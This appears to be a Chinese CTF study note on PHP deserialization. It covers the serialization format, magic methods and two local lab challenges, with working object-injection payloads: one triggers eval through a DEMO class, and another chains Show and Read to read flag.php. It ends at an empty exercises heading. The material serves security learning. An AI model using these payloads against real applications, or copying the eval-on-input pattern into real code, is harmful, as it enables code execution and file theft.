---
title: "系统1：php反序列化"
tags:
  - ctf
  - web方向
  - 系统学习部分
---

>[!tips]
>文件放在了ubuntu里边

反序列化就相当于新建了一个类,这个类中会有很多方法

**序列化:将变量转换为可保存或传输的字符串的形式的过程**;实现的函数是`serialize()`
**反序列化:就是将字符串转换为原来的变量使用,即序列化的逆过程**;实现的函数是`unserialize()`
### 序列化的格式

示例如下：
```php
<?php
class example{
protected $string="test";
private $integer=1;
var $null=null;
public $double=1.2;
public $bool=True;
}
echo serialize(new example());
?>
```
运行得到：
```text
O:7:"example":5:{s:9:"*string";s:4:"test";s:16:"exampleinteger";i:1;s:4:"null";N;s:6:"double";d:1.2;s:4:"bool";b:1;}
```
这里的结构就是：
```text
O:length:class name:attribute number:{attr1;value1;attr2;value2;}
```

`O`**代表对象**
`length`**类名的长度**(字节)
`class name`**类名**
`attribute number`**属性数量**
后面大括号内依次是：**属性名**和对应的**值**

例如：`s:9:"*string";s:4:"test";`就是一个**键值对**,`s`表示**字符串**,`"*string"`表示**属性名**,后面接着的是`s`表示**字符串**,长度是`4`个字节,**值**为`text`

注意到所有的属性名都是`s`类型的

其中有三个修饰符:`protected`,`private`和`public`(var?),是**用于控制属性或是方法的可见性(访问控制)的修饰符**,用来控制谁可以访问这个属性或是方法.如下:

| 修饰符         | 谁能访问                  |
| ----------- | --------------------- |
| `public`    | 任何地方（类内部、子类、类外部）都能访问  |
| `protected` | **只有本类和子类**能访问，类外部不能  |
| `private`   | **只有本类**能访问，子类和类外部都不能 |
举例如下(ds):
```php
class A {
    public    $pub = "公开";
    protected $pro = "受保护";
    private   $pri = "私有";

    public function show() {
        echo $this->pub;  // ✅ 本类内可访问
        echo $this->pro;  // ✅ 本类内可访问
        echo $this->pri;  // ✅ 本类内可访问
    }
}

class B extends A {
    public function showB() {
        echo $this->pub;  // ✅ 子类可访问 public
        echo $this->pro;  // ✅ 子类可访问 protected
        echo $this->pri;  // ❌ 子类不能访问 private
    }
}

$a = new A();
echo $a->pub;  // ✅ 类外部可访问 public
echo $a->pro;  // ❌ 类外部不能访问 protected
echo $a->pri;  // ❌ 类外部不能访问 private
```

在 PHP 序列化格式里，每个值开头用一个小写字母表示它的**类型**：

| 标记  | 类型                          | 示例                |
| --- | --------------------------- | ----------------- |
| `N` | NULL                        | `N;`              |
| `b` | boolean（布尔）                 | `b:1;`            |
| `i` | integer（整数）                 | `i:42;`           |
| `d` | double（浮点数）                 | `d:1.5;`          |
| `s` | **string（字符串）**             | `s:4:"test";`     |
| `a` | array（数组）                   | `a:2:{...}`       |
| `O` | object（对象）                  | `O:1:"N":2:{...}` |
| `R` | 指针引用（reference）             | `R:2;`            |
| `r` | 对象引用（object reference）      | `r:1;`            |
| `C` | 自定义序列化对象（实现 `Serializable`） | `C:...`           |

### 数组的序列化

上面的是**对象的序列化**，这里演示**数组的序列化及其格式**

```php
<?php
$arr=array('string'=>'test','integer'=>1,'null'=>null,'double'=>1.2,'bool'=>True);
echo serialize($arr);
?>
```
输出:
```text
a:5:{s:6:"string";s:4:"test";s:7:"integer";i:1;s:4:"null";N;s:6:"double";d:1.2;s:4:"bool";b:1;}
```

# 反序列化漏洞

也叫做**对象注入**，当程序在进行反序列化时，会自动调用一些函数，通过控制传入函数的参数，可以将一些恶意代码注入到函数中，导致反序列化漏洞的产生

也就是，在执行`unserialize()`时，会自动调用某些**魔术方法(magic method)**

在序列化中，只会输出属性名和属性的值，**不会输出方法**（public function之类）

条件：
1. `unserialize()`函数的参数是可控的
2. 存在可利用的魔术方法

## 属性赋值

要利用反序列化漏洞，必须向`unserialize()`函数传入构造的序列化数据（定义合适的属性值）

### 1.直接在属性中赋值

一道例题（在本地的[127.0.0.1/php反序列化.php](http://127.0.0.1/php%e5%8f%8d%e5%ba%8f%e5%88%97%e5%8c%96.php)）：

```php
<?php
show_source(__FILE__);
error_reporting(0);
class DEMO{
    public $func;
    public $arg;
    public function safe(){
        echo $this->arg;
    }
    public function evil(){
        eval($this->arg);
    }
    public function run(){
        $this->{$this->func}();
    }
    function __construct(){
        $this->func = 'evil';
    }
}
$obj=unserialize($_GET['a']);
$obj->run();
?>
```

可以看到，其中的`evil`方法可以执行`arg`中的内容,也就是说,需要想办法使得`arg`为我们想要执行的内容,同时要执行`evil`方法

题目给出了反序列化参数的入口，那么就可以构建序列化的payload：

```php
<?php
// show_source(__FILE__);
// error_reporting(0);
class DEMO{
    public $func="evil";
    public $arg="phpinfo();";
    public function safe(){
        echo $this->arg;
    }
    // public function evil(){
    //     eval($this->arg);
    // }
    // public function run(){
    //     $this->{$this->func}();
    // }
    // function __construct(){
    //     $this->func = 'evil';
    // }
}
// $obj=unserialize($_GET['a']);
// $obj->run();
$a=new DEMO;
echo serialize($a);
?>
```
输出：
```text
O:4:"DEMO":2:{s:4:"func";s:4:"evil";s:3:"arg";s:10:"phpinfo();";}
```
使用get方法传入payload，结果如下；
![Pasted image 20261022205030.png](../../../Pasted%20image%2020261022205030)
说明**注入成功**

构造payload的关键一步就是基于源码生成对应的序列化的内容

### 2.外部赋值

可以赋值**任意类型**的值，但只能操作`public`属性

### 3.构造方法赋值

## 魔术方法

php中两个下划线`__`开头的方法叫做**魔术方法**,如下:
`__construct()`
`__destruct()`
`__call()`
`__callStatic()`
`__get()`
`__set()`
`__isset()`
`__unset()`
`__sleep()`
`__wakeup()`
`__toString()`
`__invoke()`
`__set_state()`
`__clone()`
`__autoload()`
`__debugInfo()`

###  __destruct()

作用:在对象被销毁时自动调用
调用时机:对象失去所有引用,`unset()`对象,脚本结束时

### __construct()

在对象创建(new)的时候会自动调用

例如：
```php
<?php
class con{
    public $son;
    public function __construct() {
        echo "ok";
    }
}
$s=new con();
```
会自动打印`ok`
### __wakeup()

在使用`unserialize()`时自动调用

### __sleep()

在使用`serialize()`时自动调用

### __call()

在对象上下文中调用不可访问的方法时调用

### __callStatic()

静态上下文调用不可访问的方法时触发

### __get($key)

用于从不可访问的**属性**读取数据,`$key`就是不存在的属性

### __set()

用于将数据写入不可访问的属性

### __isset()

从不可访问属性上调用`isset()`或者`empty()`时调用

### __unset()

在不可访问的**属性**上使用`unset()`时调用

### __toString()

把对象当作字符串时调用

### __invoke()

当脚本尝试将对象调用为函数时调用

### __autoload()

当代码中调用不存在的类时会调用

### 来道题

放在本地phpstudy网站根目录中用于复现(`php反序列化2`)

源码:
```php
<?php
header("Content-type:text/html;charset=utf-8");
error_reporting(1);

class Read
{
    public function get_file($value)
    {
        $text = base64_encode(file_get_contents($value));
        return $text;
    }
}

class Show
{
    public $source;
    public $var ;
    public $class1;

    public function __construct($name='index.php')
    {
        $this->source = $name;
        echo $this->source.' Welcome'."<br>";
    }

    public function __toString()
    {
        $content = $this->class1->get_file($this->var);
        echo $content;
        return $content;
    }

    public function _show()
    {
        if(preg_match('/gopher|http|ftp|https|dict|\.\.|flag|file/i',$this->source))
        {
            die('hacker');
        }
        else
        {
            highlight_file($this->source);
        }
    }

    public function Change()
    {
        if(preg_match("/gopher|http|file|ftp|https|dict|\.\./i", $this->source))
        {
            echo "hacker";
        }
    }

    public function __get($key)
    {
        $function=$this->$key;
        $this->{$key}();
    }
}

if(isset($_GET['sid']))
{
    $sid=$_GET['sid'];
    $config=unserialize($_GET['config']);
    $config->$sid();
}
else
{
    $show =new Show('php反序列化2.php');
    $show->_show();
}
```
可以传入两个参数:`sid`和`config`，且`config`会被反序列化,并执行`$config->$sid();`

```php
    public function __construct($name='index.php')
    {
        $this->source = $name;
        echo $this->source.' Welcome'."<br>";
    }
```
当new了一个新的对象时,会执行`__construct()`,如果没传入`name`就会定义`name`为`index.php`(好吧跟payload没关系)

```php
public function __toString()
    {
        $content = $this->class1->get_file($this->var);
        echo $content;
        return $content;
    }
```
这里的魔术方法`__toString()`是关键,当**对象被当作字符串使用**时就会调用,比如:
- 使用`echo $obj;`或是`print $obj;`
- 使用字符串拼接,如:`$str='Hello'.$obj;`
- 使用`strlen($obj);`计算长度时

这里的逻辑就是:`class1`是一个可以调用的**对象**,同时调用其中的`get_file()`方法,其实就是说明了我们需要调用的**类**就是`Read`,通过反序列化令`class1`的值为`Read`,同时将`var`赋值为`flag.php`,保证`get_file()`方法能够读取到flag文件;`config`为序列化的类`Show`,`sid`为`__toString`,这里ds给出的说法是:

>**PHP 在使用变量进行动态方法调用时，会绕过对魔术方法的语法检查。**

这里构建序列化生成脚本时，要注意：var是在类`Show`中的,同时在类`Show`中要调用`Read`,也就应该将`class1`定义为一个`Read`的实例

脚本如下:
```php
<?php
class Read
{
}
class Show
{
    public $source;
    public $var ;
    public $class1;
}

$s=new Show();
$s->class1=new Read;
$s->var='flag.php';
echo urlencode(serialize($s));
```
这里不是字符串的要用到**外部赋值法**
运行得到:
```text
O:4:"Show":3:{s:6:"source";N;s:3:"var";s:8:"flag.php";s:6:"class1";O:4:"Read":0:{}}
```

最后的payload为:
```payload
?config=O:4:"Show":3:{s:6:"source";N;s:3:"var";s:8:"flag.php";s:6:"class1";O:4:"Read":0:{}}&&sid=__toString
```
得到flag:
```base64
PD9waHANCi8vIGZsYWd7bG9jYWxfdGVzdF8xMjM0NTZ9DQokZmxhZyA9ICdmbGFne2xvY2FsX3Rlc3RfMTIzNDU2fSc7
```
编码可以得到:
```flag
<?php
// flag{local_test_123456}
$flag = 'flag{local_test_123456}';
```

这题还可以通过触发魔术方法的特性来解题，~~算了吧~~有时间一定。

这题对于我来说有点晕了,需要好好学一下pop链了

这里附上在qingcen做的pop题目：

## 做题！


